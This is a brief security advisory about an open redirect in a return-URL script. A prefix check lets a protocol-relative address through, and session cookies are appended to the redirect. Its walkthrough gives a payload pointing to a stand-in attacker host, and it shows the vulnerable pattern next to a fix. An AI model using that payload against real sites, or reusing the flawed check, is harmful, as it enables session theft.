# Back where you came from, but whose page is it?

## Root Cause & Classification

- **CWE:** CWE-601 (Open Redirect)
- **OWASP Reference:** OWASP A05:2025 Injection

A prefix test lets a protocol-relative address through, and the ticket travels with it.

## Verification Walkthrough

1. Read the return script.
2. Send `next=//exploit.attacker.example/c`.
3. Read the ticket in the access log.

## Vulnerable Pattern

```ts
if (next.charAt(0) === '/') location.href = next + '?' + document.cookie;
```

## Fixed Implementation

```ts
const url = new URL(next, location.origin);
if (url.origin === location.origin) location.href = url.pathname;
```

## Remediation Checklist

- Compare parsed origins.
- Never put credentials in URLs.
